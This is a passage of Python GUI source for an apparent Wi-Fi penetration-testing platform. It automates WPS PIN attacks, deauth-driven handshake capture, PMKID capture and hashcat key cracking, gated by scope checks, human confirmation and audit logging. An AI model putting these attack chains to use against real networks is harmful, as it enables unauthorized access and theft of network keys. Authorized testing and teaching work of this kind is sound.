                # FAIL_NEXT_STEP["no_pmkid_tool"]). Offer it and
                # let the human confirm the DIFFERENT method in
                # the confirm dialog below — never switch silently
                # to an attack the user did not confirm.
                if not self._confirm(
                        "PMKID 不可用",
                        f"{reason2}\n\nPMKID 工具缺失，改走握手 + hashcat？\n"
                        f"（同一目标、同一信道，下面会重新确认一次）"):
                    self.log("PMKID 不可用，用户未改走握手链。")
                    return
                self.log(f"PMKID 工具缺失（{reason2}），用户确认改走握手链。")
                method = "handshake"
        if not self.parallel.can_start():
            self._alert("并行已满", "已有 2 个任务在攻击中，请先等一个完成或一键停止。")
            return
        method_name = {"wps": "WPS", "wps-pin": "WPS -p（已知 PIN）",
                       "handshake": "握手+hashcat", "pmkid": "PMKID"}[method]
        # v0.4.11 WPS -p: the known PIN is entered ONLY in a masked
        # dialog (password-style, shows dots). It is never printed
        # in the confirm dialog below, never logged, never written
        # to tasks.db or the audit log.
        pin = ""
        if method == "wps-pin":
            pin = self._ask_text("WPS -p：已知 PIN",
                                         "输入已知的 8 位 WPS PIN（只显示圆点）：",
                                         show="*")
            if pin is None:
                self.log("WPS -p 已取消：未输入 PIN。")
                return
            try:
                validate_wps_pin(pin)
            except ValueError as exc:
                self._alert("PIN 格式不对", str(exc))
                return
        if not self._confirm("人工确认", f"确认攻击约定目标？\nSSID：{ap['ssid']}\nBSSID：{ap['bssid']}\n"
                                  f"信道：{ap['channel']}\n方法：{method_name}\n\n"
                                  f"范围已校验：{reason}"):
            self.log("人工确认取消，未启动。")
            return
        tid = self.store.create_task(ap["ssid"], ap["bssid"], str(ap["channel"]), method_name)
        try:
            self.store.transition(tid, "已发现")
            self.store.transition(tid, "攻击中")
        except ValueError:
            pass
        # Per-item approval, written to audit BEFORE execution starts
        # (P0-1 rule: 放行记录先落审计再执行).
        if not self._audit_event(
                "批准", action=f"人工确认攻击 #{tid} {method_name}",
                target=f"{ap['ssid']} {ap['bssid']}",
                detail_ref=f"信道 {ap['channel']}，范围已校验：{reason}",
                result="已批准，开始执行"):
            self._audit_fail_closed("攻击批准审计写入")
            return
        self._refresh_tasks()
        thread = threading.Thread(target=self._attack_thread,
                                  args=(tid, ap, method), kwargs={"pin": pin},
                                  daemon=True)
        thread.start()
        self.log(f"任务 #{tid} 已入队：{ap['ssid']} {method_name}")

    def _attack_thread(self, tid: int, ap: dict, method: str, pin: str = "") -> None:
        """Worker thread: channel switch → chain → hashcat. Never touches Tk directly."""
        q = self._ui_queue
        if self.demo:
            for pct in (10, 30, 50, 70):
                q.put(("progress", (tid, {"progress": float(pct)})))
                q.put(("log", f"演示：任务 #{tid} {method} 进度 {pct}%（样例，未执行真实攻击）"))
                time.sleep(0.3)
            q.put(("task_done", (tid, "失败", "演示模式，未执行真实攻击")))
            return
        # Auto channel switch first; fail honestly on wrong channel.
        try:
            ch = int(ap["channel"])
        except (TypeError, ValueError):
            ch = 0
        # getattr defaults keep the worker usable from the old
        # minimal test doubles (v0.4.8); the real Dashboard always
        # sets both in __init__ from hardware auto-detection.
        monitor_iface = getattr(self, "_monitor_iface", "wlan1mon")
        attack_iface = getattr(self, "_attack_iface", "wlan1")
        if ch:
            ok, reason = nic.switch_channel(ch, monitor_iface, attack_iface)
            q.put(("log", f"换信道 {monitor_iface} → {ch}：{'PASS' if ok else 'FAIL'}（{reason}）"))
            if not ok:
                q.put(("task_done", (tid, "失败", f"换信道失败：{reason}")))
                return
        runner = ChainRunner(
            # v0.4.12: reaver prints the PIN/PSK in its own output
            # lines, so BOTH WPS paths (Pixie and -p) feed the log
            # callback through the redactor. The parser still sees
            # the raw line (ChainRunner calls log_cb and parser
            # separately), so credential extraction is unaffected.
            log_cb=(lambda line: _put_log_bounded(q, redact_reaver_line(line)))
            if method in ("wps", "wps-pin")
            else (lambda line: _put_log_bounded(q, line)),
            progress_cb=lambda p: q.put(("progress", (tid, p))))
        if not self.parallel.register(tid, runner):
            q.put(("task_done", (tid, "失败", "并行已满")))
            return
        try:
            if method == "wps":
                self._run_wps(tid, ap, runner, q)
            elif method == "wps-pin":
                self._run_wps_pin(tid, ap, runner, q, pin)
            elif method == "pmkid":
                self._run_pmkid(tid, ap, runner, q)
            else:
                self._run_handshake(tid, ap, runner, q)
        except Exception as exc:  # v0.4.8: a thread crash must never
            # leave a task stuck at 攻击中 with no outcome (Kali
            # 2026-11-24 09:09: the handshake thread died on a
            # cross-thread SQLite error and the task sat 20 min).
            q.put(("log", f"任务 #{tid} 异常：{exc!r}"))
            q.put(("task_done", (tid, "失败", f"任务异常：{exc}")))
        finally:
            self.parallel.unregister(tid)

    def _run_wps_pin(self, tid: int, ap: dict, runner: ChainRunner,
                     q: queue.Queue, pin: str) -> None:
        """WPS -p: known PIN -> PSK (v0.4.11).

        Proven manually on asus3000 (Kali 2026-11-24): full M1-M7,
        'Pin cracked in 33 seconds', WPA PSK retrieved — while
        Pixie-Dust failed four times on the same AP. Runs
        `reaver -p <PIN>` (no -K 1, no Pixie). The PIN and the PSK
        never reach the log queue, the audit log, or tasks.db:
        every reaver line is redacted before the log callback, the
        task note carries no PIN/PSK, and the PSK lives only in
        memory (self._cracked_psk) for the task-detail dialog.
        """
        parser = parse_reaver_line
        # The runner was built in _attack_thread with a redacting
        # log callback for wps-pin — use it, not a second runner:
        # the registered runner is the one one-click stop kills.
        res = runner.run(
            wps_pin_command(ap["bssid"], str(ap["channel"]), pin,
                            iface=self._monitor_iface),
            timeout_s=900, parser=parser)
        parsed = res["parsed"]
        if parsed.get("psk"):
            self._cracked_psk[tid] = parsed["psk"]
            self.store.update_progress(tid, progress=100.0,
                                       wps_status="WPS -p 已破解")
            q.put(("task_done", (tid, "已破解", "WPS -p 已破解：PSK 仅任务详情可见")))
        elif parsed.get("locked_hint"):
            q.put(("task_done", (tid, "失败", "WPS 已锁定：改走握手 + hashcat")))
        elif res["timed_out"]:
            q.put(("task_done", (tid, "失败", "WPS -p 超时被停止")))
        else:
            q.put(("task_done", (tid, "失败", "WPS -p 未破解：看日志原文")))

    def _run_wps(self, tid: int, ap: dict, runner: ChainRunner, q: queue.Queue) -> None:
        """Pixie-Dust WPS (v0.4.12: PIN leak fixed).

        The recovered PIN is NEVER persisted: it used to be written
        into tasks.db twice (tasks.wps_status AND the task_done note
        -> task_events.note, which the report also renders), so a
        Pixie success leaked the PIN to disk. Now both carry only
        the redacted marker "PIN: ***". The recovered PSK, if any,
        lives only in memory (self._cracked_psk) for the task-detail
        dialog, exactly like the -p path.
        """
        parser = parse_reaver_line
        res = runner.run(wps_command(ap["bssid"], str(ap["channel"]),
                                     iface=self._monitor_iface),
                         timeout_s=900, parser=parser)
        parsed = res["parsed"]
        if parsed.get("pin"):
            if parsed.get("psk"):
                self._cracked_psk[tid] = parsed["psk"]
            self.store.update_progress(tid, progress=100.0,
                                       wps_status="WPS 已破解（PIN: ***）")
            q.put(("task_done", (tid, "已破解", "WPS 已破解（PIN: ***）")))
        elif parsed.get("locked_hint"):
            q.put(("task_done", (tid, "失败", "WPS 已锁定：改走握手 + hashcat")))
        elif res["timed_out"]:
            q.put(("task_done", (tid, "失败", "WPS 超时被停止")))
        else:
            q.put(("task_done", (tid, "失败", "WPS 未破解：看日志原文")))

    def _run_hashcat(self, tid: int, hc22000: str, runner: ChainRunner,
                     q: queue.Queue, label: str) -> bool:
        """Shared hashcat step for the handshake and PMKID chains.

        The two chains used to duplicate this block (same 1800 s
        run, same Recovered/Exhausted checks) with different notes
        — duplication is how one chain's fix never reaches the
        other. Both call this now. Returns True if cracked.

        Outcome rules (all distinct — the old code collapsed
        timeout / tool error / genuinely-not-in-wordlist into one
        'hashcat 未破解：看日志原文'):
          - wordlist missing -> fail at once, never run hashcat;
          - Recovered > 0, a cracked `WPA*...:password` line, or
            Status Cracked -> 已破解; the PSK is recovered from the
            live output, or — when the potfile already held the
            crack and hashcat prints no cracked line — via
            `hashcat --show` on a throwaway runner whose log
            callback DISCARDS every line (--show output holds the
            PSK and must never reach the GUI log). The PSK lives
            only in memory (self._cracked_psk) for the task-detail
            dialog, exactly like the WPS paths; the task note is
            generic and carries no PSK;
          - timeout -> '超时被停止'; non-zero rc -> '失败（rc=…）';
          - Exhausted 0/1 -> '密码不在 sage.policy.txt'.
        The hashcat run itself goes through ChainRunner (select
        read loop + DEVNULL stdin) with the GUI's bounded log
        callback, so the 2000-line log cap and the timeout both
        apply to it like any other chain step.
        """
        if not os.path.exists(WORDLIST):
            q.put(("task_done", (tid, "失败",
                                 "词表缺失：~/sage.policy.txt 不存在，无法跑 hashcat")))
            return False
        res = runner.run(hashcat_command(hc22000), timeout_s=1800,
                         parser=parse_hashcat_line)
        parsed = res["parsed"]
        recovered = parsed.get("recovered") or (0, 0)
        cracked = (bool(parsed.get("psk")) or recovered[0] > 0
                   or parsed.get("status") == "Cracked")
        if cracked:
            psk = parsed.get("psk")
            if not psk:
                try:
                    show = ChainRunner(log_cb=lambda line: None)
                    show_res = show.run(hashcat_show_command(hc22000),
                                        timeout_s=60,
                                        parser=parse_hashcat_line)
                    psk = show_res["parsed"].get("psk")
                except Exception as exc:  # hashcat missing etc.:
                    # --show is only retrieval; the crack itself
                    # still stands without it.
                    q.put(("log", f"hashcat --show 未取回 PSK：{exc!r}"))
            if psk:
                self._cracked_psk[tid] = psk
            self.store.update_progress(tid, progress=100.0)
            q.put(("task_done", (tid, "已破解",
                                 f"{label} 已破解：PSK 仅任务详情可见")))
            return True
        if res["timed_out"]:
            q.put(("task_done", (tid, "失败", f"{label} 超时被停止")))
            return False
        rc = res.get("rc")
        if rc is not None and rc != 0:
            q.put(("task_done", (tid, "失败",
                                 f"{label} 失败（rc={rc}）：看日志原文")))
            return False
        if parsed.get("exhausted"):
            q.put(("task_done", (tid, "失败",
                                 "密码不在 sage.policy.txt：不要重跑 rockyou")))
            return False
        q.put(("task_done", (tid, "失败", f"{label} 未破解：看日志原文")))
        return False

    def _run_handshake(self, tid: int, ap: dict, runner: ChainRunner, q: queue.Queue) -> None:
        prefix = f"/tmp/vizcrack-{tid}"
        # 1) capture (pcap: the chain needs a .cap, csv-only writes none)
        runner.run(handshake_capture_command(str(ap["channel"]), prefix,
                                             iface=self._monitor_iface), timeout_s=45)
        # 2) deauth broadcast to stir a handshake
        runner.run(deauth_command(ap["bssid"], iface=self._monitor_iface), timeout_s=30)
        # 3) capture again AFTER the deauth, on its own prefix: airodump
        # never overwrites an existing dump, so reusing `prefix` would
        # write -02.cap while the code below reads -01.cap (v0.4.3
        # live-scan bug, same class). The handshake can only be in
        # the post-deauth capture; fall back to the pre-deauth one.
        post_prefix = prefix + "-post"
        runner.run(handshake_capture_command(str(ap["channel"]), post_prefix,
                                             iface=self._monitor_iface), timeout_s=30)
        # Newest cap per prefix (see newest_cap): airodump bumps
        # -01 -> -02 -> -03 when a same-prefix file already exists,
        # so hardcoding -01.cap misses on repeat runs of one task id.
        cap = newest_cap(post_prefix) or newest_cap(prefix)
        hc22000 = prefix + ".hc22000"
        # Stale-output rule (see _remove_stale_file): a previous
        # run's .hc22000 must never stand in for this run. The old
        # code only checked 'exists' after the convert, so a failed
        # capture + a stale file silently ran hashcat on the WRONG
        # handshake and could report a stale crack as this task's.
        _remove_stale_file(hc22000)
        if not cap:
            q.put(("task_done", (tid, "失败", "未抓到握手：确认客户端在线且有流量，重新 deauth 后再抓一次")))
            return
        self.store.update_progress(tid, handshake_file=cap)
        if not shutil.which("hcxpcapngtool"):
            q.put(("task_done", (tid, "失败", "未装 hcxpcapngtool：无法把 .cap 转 .hc22000")))
            return
        conv = runner.run(hcxpcapngtool_convert_command(cap, hc22000),
                          timeout_s=60)
        if conv["timed_out"]:
            q.put(("task_done", (tid, "失败", "转换超时被停止：.cap 转 .hc22000 未完成")))
            return
        if conv.get("rc") not in (None, 0):
            q.put(("task_done", (tid, "失败", f"转换失败（rc={conv['rc']}）：看日志原文")))
            return
        if not os.path.exists(hc22000):
            q.put(("task_done", (tid, "失败", "转换失败：.cap 里无有效握手，hcxpcapngtool 未产出 .hc22000")))
            return
        self.store.update_progress(tid, handshake_file=hc22000)
        check = validate_handshake_file(hc22000)
        q.put(("log", f"握手校验：{check['reason']}（{check['tool']}）"))
        if check["checked"] and not check.get("has_handshake"):
            q.put(("task_done", (tid, "失败", "握手校验失败：文件无有效握手")))
            return
        self._run_hashcat(tid, hc22000, runner, q, "hashcat")

    def _run_pmkid(self, tid: int, ap: dict, runner: ChainRunner, q: queue.Queue) -> None:
        # Fail fast if the tools vanished after _start_attack
        # checked them (the button is disabled then, but this is
        # the net for a direct/queued call): never run a capture
        # whose convert step cannot exist.
        ok, reason = pmkid_tools_present()
        if not ok:
            q.put(("task_done", (tid, "失败", f"PMKID 工具缺失：{reason}，改走握手链")))
            return
        prefix = f"/tmp/vizcrack-pmkid-{tid}"
        pcapng = prefix + ".pcapng"
        hc22000 = prefix + ".hc22000"
        # Same stale-output rule as the handshake chain: a previous
        # run's .pcapng/.hc22000 must never stand in for this run's
        # capture when the new capture fails.
        _remove_stale_file(pcapng)
        _remove_stale_file(hc22000)
        # hcxdumptool takes the PHYSICAL card (see PMKID_IFACE in
        # chains.py): it enables monitor mode itself via ioctl()
        # and upstream warns against logical/virtual monitor
        # interfaces such as wlan1mon. The old code passed the
        # monitor interface, which hcxdumptool explicitly does not
        # support. Note: hcxdumptool leaves the card in monitor
        # mode — restore it from the NIC panel afterwards, as after
        # any monitor-mode use.
        attack_iface = getattr(self, "_attack_iface", "wlan1")
        # Capture runs until the timeout kills it (like airodump):
        # timed_out here is the normal end of capture, not a failure.
        runner.run(pmkid_capture_command(str(ap["channel"]), prefix,
                                         iface=attack_iface), timeout_s=120)
        if not os.path.exists(pcapng):
            q.put(("task_done", (tid, "失败", "PMKID 未抓到包：确认目标在线")))
            return
        conv = runner.run(pmkid_convert_command(pcapng, hc22000), timeout_s=60)
        if conv["timed_out"]:
            q.put(("task_done", (tid, "失败", "PMKID 转换超时被停止")))
            return
        if conv.get("rc") not in (None, 0):
            q.put(("task_done", (tid, "失败", f"PMKID 转换失败（rc={conv['rc']}）：看日志原文")))
            return
        if not os.path.exists(hc22000):
            q.put(("task_done", (tid, "失败", "PMKID 转换失败：无有效 PMKID")))
            return
        self.store.update_progress(tid, handshake_file=hc22000)
        check = validate_handshake_file(hc22000)
        q.put(("log", f"PMKID 握手校验：{check['reason']}（{check['tool']}）"))
        if check["checked"] and not check.get("has_handshake"):
            q.put(("task_done", (tid, "失败", "PMKID 校验失败：文件无有效 PMKID/握手")))
            return
        self._run_hashcat(tid, hc22000, runner, q, "PMKID hashcat")

    def _deauth_selected_station(self) -> None:
        allowed, gate_reason = self._gate_active_action("deauth")
        if not allowed:
            self.log(f"主动动作被拒：{gate_reason}")
            self._alert("主动动作被拒", gate_reason)
            return
        st = self._selected_station()
        if not st:
            self._alert("未选设备", "请先在连接设备列表里点选一个设备。")
            return
        ap = self._selected_ap()
        bssid = st.get("bssid") or (ap["bssid"] if ap else "")
        ok, reason = self.scope.check(bssid=bssid)
        if not ok:
            self.log(f"越界拒绝：{reason}，未执行 deauth。")
            self._alert("越界拒绝", reason)
            return
        if self.demo:
            self.log(f"演示：对设备 {st['mac']} deauth（样例，未执行）。")
            return
        cmd = deauth_station_command(bssid, st["mac"], iface=self._monitor_iface)
        self.log(f"对选中设备 deauth：{' '.join(cmd)}")
        runner = ChainRunner(log_cb=self.log)
        runner.run(cmd, timeout_s=30)

    # -- live scan (P0) ---------------------------------------------------------
    def _rebuild_monitor(self) -> None:
        """Rebuild the monitor interface in-platform (v0.4.14, merged into v0.4.16).

        This is the v2 setup script's job, done inside the platform
        so the teacher's machine (which has no ~/setup-wlan1mon-v2.sh)
        can scan too. The script is used when present; otherwise
        start_interface_commands falls back to `iw dev <parent>
        interface add <mon> type monitor` + up — no external file
        needed. The rebuild locks the channel the scan will follow
        (current_scan_channel), not always 6.

        Safety: refuse while a live scan is running — rebuilding
        deletes wlan1mon under a running airodump and orphans it
        (same rule as the script: stop the scan first, rebuild,
        then start a fresh scan).
        """
        if self.demo:
            self.log("演示模式：重建监听口未执行（样例）。")
            return
        if self._scan_proc is not None:
            self.log("重建监听口被拒：实时扫描正在运行，先点「停止实时扫描」，再重建。")
            self._alert("扫描正在运行",
                        "先点「停止实时扫描」，再重建监听口（重建会删掉正在被扫描用的监听口）。")
            return
        ch, ch_reason = nic.current_scan_channel(self._monitor_iface,
                                                 self._attack_iface)
        cmds = nic.start_interface_commands(self._monitor_iface, channel=ch)
        for res in nic.run_commands(cmds):
            self.log(f"重建监听口：{' '.join(res['cmd'])} → rc={res['rc']} {res['out'][:120]}")
        ready, reason = nic.wlan1mon_ready(self._monitor_iface)
        self.log(f"重建监听口（信道 {ch}，{ch_reason}）：{'就绪' if ready else '未就绪'}（{reason}）")
        if not ready:
            self._alert(f"{self._monitor_iface} 未就绪",
                        f"重建后 {self._monitor_iface} 仍未就绪（{reason}）。"
                        f"终端可再跑一次：sudo ~/setup-wlan1mon-v2.sh {ch}")
        self._refresh_nic()
        self._refresh_preflight()

    def _start_live_scan(self) -> None:
        allowed, gate_reason = self._gate_active_action("live scan")
        if not allowed:
            self.log(f"主动动作被拒：{gate_reason}")
            self._alert("主动动作被拒", gate_reason)
            return
        if self.demo:
            self.log("演示模式：实时扫描用样例数据，不启动 airodump。")
            return
        ready, reason = nic.wlan1mon_ready(self._monitor_iface)
        if not ready:
            # v0.4.14: offer the in-platform rebuild here instead of
            # only telling the user to go fix it elsewhere — when
            # wlan1mon is missing there is no wlan1mon row in the NIC
            # panel to click, so "先去网卡面板启动" was a dead end
            # (Kali 2026-11-25 19:25: wlan1mon missing, scan refused).
            self.log(f"实时扫描未启动：{self._monitor_iface} 未就绪（{reason}）。")
            if not self._confirm(
                    f"{self._monitor_iface} 未就绪",
                    f"{self._monitor_iface} 未就绪（{reason}）。\n\n"
                    "现在重建监听口吗？（平台内重建，不用去终端跑脚本）"):
                self.log("用户取消重建监听口，实时扫描未启动。")
                return
            self._rebuild_monitor()
            ready, reason = nic.wlan1mon_ready(self._monitor_iface)
            if not ready:
                self.log(f"实时扫描未启动：重建后 {self._monitor_iface} 仍未就绪（{reason}）。")
                return
        if self._scan_proc is not None:
            self.log("实时扫描已在运行。")
            return
        self._scan_stop.clear()
        thread = threading.Thread(target=self._scan_thread, daemon=True)
        thread.start()
        self.log(f"实时扫描已启动（airodump-ng 全信道跳频，{self._monitor_iface}）。")

    def _stop_live_scan(self) -> None:
        """Stop ONLY the live scan (v0.4.9).

        Promised 2026-11-24 09:07: the user asked whether the live
        scan can be stopped after a handshake starts. There was no
        scan-only control — _scan_stop was set only by _stop_all
        (one-click stop: kills attack tasks AND triggers the Kill
        Switch lock) and _on_close. This sets the scan flag and
        reaps the scan proc only: attack tasks keep running, no
        lock is set, no task is marked failed.
        """
        proc = self._scan_proc
        if proc is None:
            self.log("实时扫描未在运行。")
            return
        self._scan_stop.set()
        _reap_scan_proc(proc)
        if self._scan_proc is proc:
            self._scan_proc = None
        self.log("实时扫描已停止（仅停止扫描，攻击任务不受影响，未触发 Kill Switch）。")

    def _start_scan_proc(self, cmd: list[str]) -> subprocess.Popen | None:
        """Start airodump, retrying once via pkexec if it dies at once.

        As a normal user airodump-ng exits immediately (no CAP_NET_ADMIN /
        CAP_NET_RAW) and leaves a <defunct> zombie with no CSV at all
        (Kali 2026-11-23 23:38) — the old code kept claiming the scan was
        running. Direct first (works as root, or with file capabilities
        on airodump-ng); pkexec second (graphical password prompt).
        Returns the live process, or None after logging the failure.
        """
        def _spawn(c: list[str]) -> subprocess.Popen | None:
            try:
                # v0.4.9: stdin DEVNULL, same as ChainRunner — a
                # scan/scan-retry tool must never inherit the launch
                # terminal's stdin and block on it (see chains.py).
                return subprocess.Popen(
                    c, stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL, start_new_session=True)
            except OSError as exc:
                self._ui_queue.put(("log", f"实时扫描启动失败：{exc}"))
                return None

        proc = _spawn(cmd)
        if proc is None:
            return None
        # v0.4.7: register the proc with the Dashboard IMMEDIATELY,
        # before the 2 s liveness check — the old code only assigned
        # self._scan_proc after the check returned, so a close during
        # those 2 s found _scan_proc None, reaped nothing, and the
        # scan thread then stored the live proc and orphaned it (the
        # e2e SIGTERM test caught exactly this race).
        self._scan_proc = proc
        time.sleep(2)
        if proc.poll() is None:
            return proc
        rc = proc.poll()
        _reap_scan_proc(proc)
        self._scan_proc = None
        if self._scan_stop.is_set():
            # Closing while the scan was starting: never retry, the
            # user already asked to stop.
            return None
        if os.geteuid() != 0:
            pk_cmd = nic.privileged(cmd)
            if pk_cmd != cmd:
                self._ui_queue.put(
                    ("log", f"airodump 直接启动失败（rc={rc}），改用 pkexec 重试。"))
                proc2 = _spawn(pk_cmd)
                if proc2 is None:
                    return None
                self._scan_proc = proc2
                time.sleep(2)
                if proc2.poll() is None:
                    return proc2
                rc2 = proc2.poll()
                _reap_scan_proc(proc2)
                self._scan_proc = None
                self._ui_queue.put(
                    ("log", f"实时扫描启动失败：airodump 经 pkexec 也退出了（rc={rc2}）；请以 root 启动平台，或给 airodump-ng 文件权限（sudo setcap cap_net_raw,cap_net_admin+eip $(which airodump-ng)）。"))
                return None
        self._ui_queue.put(
            ("log", f"实时扫描启动失败：airodump 已退出（rc={rc}），可能缺 root 权限。"))
        return None

    def _scan_thread(self) -> None:
        # v0.4.3: airodump-ng never overwrites an existing dump file —
        # if /tmp/vizcrack-scan-01.csv already exists it silently writes
        # -02.csv instead, while this thread kept reading the stale
        # -01.csv (Kali 2026-11-21 17:25: -01.csv mtime 16:58, platform
        # airodump running since 17:20, GUI frozen on 16:58 data).
        # A per-run timestamped prefix guarantees a fresh -01.csv.
        prefix = scan_prefix()
        proc = self._start_scan_proc(
            airodump_hop_command(prefix, iface=self._monitor_iface))
        if proc is None:
            self._scan_proc = None
            return
        self._scan_proc = proc
        csv_path = prefix + "-01.csv"
        while not self._scan_stop.is_set():
            if proc.poll() is not None:
                self._ui_queue.put(
                    ("log", f"实时扫描已停止：airodump 已退出（rc={proc.poll()}）。"))
                break
            time.sleep(5)
            try:
                with open(csv_path, encoding="utf-8", errors="ignore") as fh:
                    aps, stations = parse_airodump_csv(fh.read())
                if aps or stations:
                    self._ui_queue.put(("scan", (aps, stations)))
            except OSError:
                pass
        _reap_scan_proc(proc)
        self._scan_proc = None

    # -- task detail / history / report (P1) ------------------------------------
    def _on_task_double_click(self, _event=None) -> None:
        sel = self.task_tree.selection()
        if not sel:
            return
        try:
            tid = int(self.task_tree.item(sel[0], "values")[0])
        except (ValueError, IndexError):
            return
        self._show_task_detail(tid)

    def _show_task_detail(self, tid: int) -> None:
        task = self.store.get_task(tid)
        if not task:
            return
        win = tk.Toplevel(self.root)
        win.title(f"任务 #{tid} 详情")
        win.configure(bg=BG)
        text = (
            f"SSID：{task['ssid']}\nBSSID：{task['bssid']}\n信道：{task['channel']}\n"
            f"状态：{task['state']}\n方法：{task['method']}\n进度：{task.get('progress', 0)}%\n"
            f"PTES 阶段：{ptes_stage_name(task.get('ptes_stage', ''))}\n"
            f"ATT&CK：{task.get('attck', '待填')}（方法论清单未填之前不编造）\n"
            f"速度：{task.get('speed', '')}\nWPS：{task.get('wps_status', '')}\n"
            f"握手文件：{task.get('handshake_file', '')}\n结果：{task.get('result', '')}\n"
            f"失败原因：{task.get('fail_reason', '')}\n下一步：{task.get('next_step', '')}\n"
            f"用时：{_fmt_elapsed(self.store.elapsed_s(tid))}\n"
        )
        # v0.4.11: the PSK is shown ONLY here, from memory — never in
        # the log, audit, or tasks.db.
        if tid in self._cracked_psk:
            text += format_psk_detail_line(self._cracked_psk[tid]) + "\n"
        queue_items = [q for q in self.store.list_queue()
                       if q["task_id"] == tid]
        if queue_items:
            q = queue_items[0]
            text += (f"验证队列：{q['queue_no']} 状态 {q['status']} "
                     f"建议结论 {q.get('suggested_outcome', '') or '—'} "
                     f"验证人 {q.get('verifier', '') or '—'}\n")
        history = self.store.get_signal_history(tid)
        if history:
            text += "信号历史：\n" + "\n".join(f"  {h['power']} dBm" for h in history[:10]) + "\n"
        events = self.store.get_events(tid)
        if events:
            text += "时间线：\n" + "\n".join(
                f"  {e['old_state'] or ''} → {e['new_state']} {e['note']}" for e in events) + "\n"
        tk.Label(win, text=text, bg=BG, fg=FG, font=("Monospace", 10),
                 justify="left", anchor="w").pack(padx=12, pady=8, anchor="w")
        diag_lbl = tk.Label(win, text="AI 诊断：未诊断", bg=PANEL, fg=FG,
                            font=("Monospace", 10), wraplength=500, justify="left")
        diag_lbl.pack(padx=12, pady=4, anchor="w")

        def _diagnose_task():
            result = ai_bridge.diagnose_task(task, log_tail="\n".join(self._log_lines[-20:]))
            diag_lbl.config(text=f"AI 诊断（{result['via']}）：{result['diagnosis']}")
            self.log(f"任务 #{tid} AI 诊断（{result['via']}）：{result['diagnosis'][:150]}")

        tk.Button(win, text="AI 诊断此任务", bg=PANEL, fg=FG,
                  command=_diagnose_task).pack(padx=12, pady=4, anchor="w")
        tk.Button(win, text="关闭", bg=PANEL, fg=FG,
                  command=win.destroy).pack(padx=12, pady=8, anchor="w")

    def _show_history(self) -> None:
        win = tk.Toplevel(self.root)
        win.title("历史归档")
        win.configure(bg=BG)
        tk.Label(win, text="状态（留空=全部）：", bg=BG, fg=FG).pack(anchor="w", padx=8)
        state_e = tk.Entry(win, bg=PANEL, fg=FG)
        state_e.pack(fill="x", padx=8)
        tk.Label(win, text="搜索（SSID/BSSID/方法/结果）：", bg=BG, fg=FG).pack(anchor="w", padx=8)
        q_e = tk.Entry(win, bg=PANEL, fg=FG)
        q_e.pack(fill="x", padx=8)
        tree = ttk.Treeview(win, columns=TASK_COLUMNS, show="headings", height=10)
        for col in TASK_COLUMNS:
            tree.heading(col, text=col)
            tree.column(col, width=TASK_WIDTHS.get(col, 110), anchor="w")
        tree.pack(fill="both", expand=True, padx=8, pady=4)

        def _refresh():
            for row in tree.get_children():
                tree.delete(row)
            for t in self.store.filter_tasks(state=state_e.get().strip() or None,
                                             query=q_e.get().strip()):
                tree.insert("", "end", values=(
                    t["id"], t["ssid"], t["bssid"], t["channel"], t["state"],
                    t["method"], f"{t.get('progress') or 0:.0f}%",
                    _fmt_elapsed(self.store.elapsed_s(t["id"])),
                    t["next_step"] or t["result"] or ""))
        tk.Button(win, text="筛选", bg=PANEL, fg=FG, command=_refresh).pack(padx=8, anchor="w")

        def _replay():
            path = filedialog.askopenfilename(title="选择要回放的日志文件",
                                              filetypes=[("日志", "*.txt"), ("全部", "*.*")])
            if not path:
                return
            try:
                with open(path, encoding="utf-8", errors="ignore") as fh:
                    lines = [ln.rstrip("\n") for ln in fh]
            except OSError as exc:
                self._alert("回放失败", str(exc))
                return
            self.log(f"日志回放：{path}（{len(lines)} 行）")
            for i, line in enumerate(lines):
                self.root.after(i * 50, lambda l=line: self.log(f"[回放] {l}"))
        tk.Button(win, text="回放日志文件", bg=PANEL, fg=FG, command=_replay).pack(padx=8, pady=4, anchor="w")
        _refresh()

    def _export_report(self) -> None:
        try:
            dest = report.export_evidence_pack(
                self.store, self.scope, self._preflight_items(),
                self._log_lines, target_label="all",
                audit_dir=os.path.join(self._base_dir, "audit"))
            self.log(f"证据包已导出：{dest}")
            self._audit_event("读取导出", action="导出报告 / 证据包",
                              detail_ref=dest, result="已导出（含审计副本）")
            self._alert("导出完成", f"报告 + 证据包已导出：\n{dest}\n\n含 report.html、tasks.json、queue.json、log.txt、tasks.db、audit.log（副本）")
        except OSError as exc:
            self._alert("导出失败", str(exc))

    # -- actions -------------------------------------------------------------
    def on_stop(self) -> None:
        """One-click stop (v0.4): kill subprocesses, stop scan, mark
        tasks failed — AND lock the platform (Kill Switch). No new
        attack can start until the user explicitly unlocks it."""
        self._stop_all(lock=True)

    def _stop_all(self, lock: bool) -> None:
        """Stop everything. lock=True (the stop button / NIC stop)
        also triggers the Kill Switch lock; lock=False is only for
        window-close cleanup, which stops subprocesses without
        locking the platform."""
        self._scan_stop.set()
        _reap_scan_proc(self._scan_proc)
        self._scan_proc = None
        self.parallel.stop_all()
        for t in self.store.attacking_tasks():
            try:
                self.store.transition(t["id"], "失败", note="一键停止",
                                      fail_reason="手动停止",
                                      next_step="检查日志，确认网卡已恢复")
            except ValueError:
                pass
        self.log("已一键停止：子进程已杀，任务已标记失败（失败任务已入验证队列）。")
        if lock:
            if self.killswitch.lock("一键停止（人工）"):
                self.log("Kill Switch 已触发：平台已锁定，需解除锁定才能再动手。")
            self._refresh_lock_state()
        self._refresh_tasks()
        self._refresh_queue()

    def on_ai_diagnose(self) -> None:
        summary = f"AP {len(self.aps)} 个，设备 {len(self.stations)} 个，" \
                  f"任务统计 {self.store.stats()}"
        result = ai_bridge.diagnose(summary, log_tail="\n".join(self._log_lines[-20:]))
        self.ai_lbl.config(text=result["diagnosis"][:300])
        self.log(f"AI 诊断（{result['via']}）：{result['diagnosis'][:200]}")

    def _tick(self) -> None:
        # A close requested by a signal (terminal closed / Ctrl+C /
        # kill) is handled here, on the main thread — never inside
        # the signal handler itself.
        if self._close_requested.is_set():
            self._on_close()
            return
        # Elapsed time only — never a countdown (no 8-min rule).
        elapsed = int(time.time() - self.start_time)
        self.elapsed_lbl.config(text=f"已用时 {elapsed // 60:02d}:{elapsed % 60:02d}")
        self._drain_queue()
        try:
            self.root.after(500, self._tick)
        except tk.TclError:
            pass

    def _on_close(self) -> None:
        # Window close stops subprocesses but does NOT trigger the
        # Kill Switch lock (closing the window is cleanup, not an
        # emergency stop).
        self._scan_stop.set()
        self._stop_all(lock=False)
        try:
            self.root.destroy()
        except tk.TclError:
            pass


def run_gui(demo: bool = False) -> None:
    root = tk.Tk()
    scope = Scope()
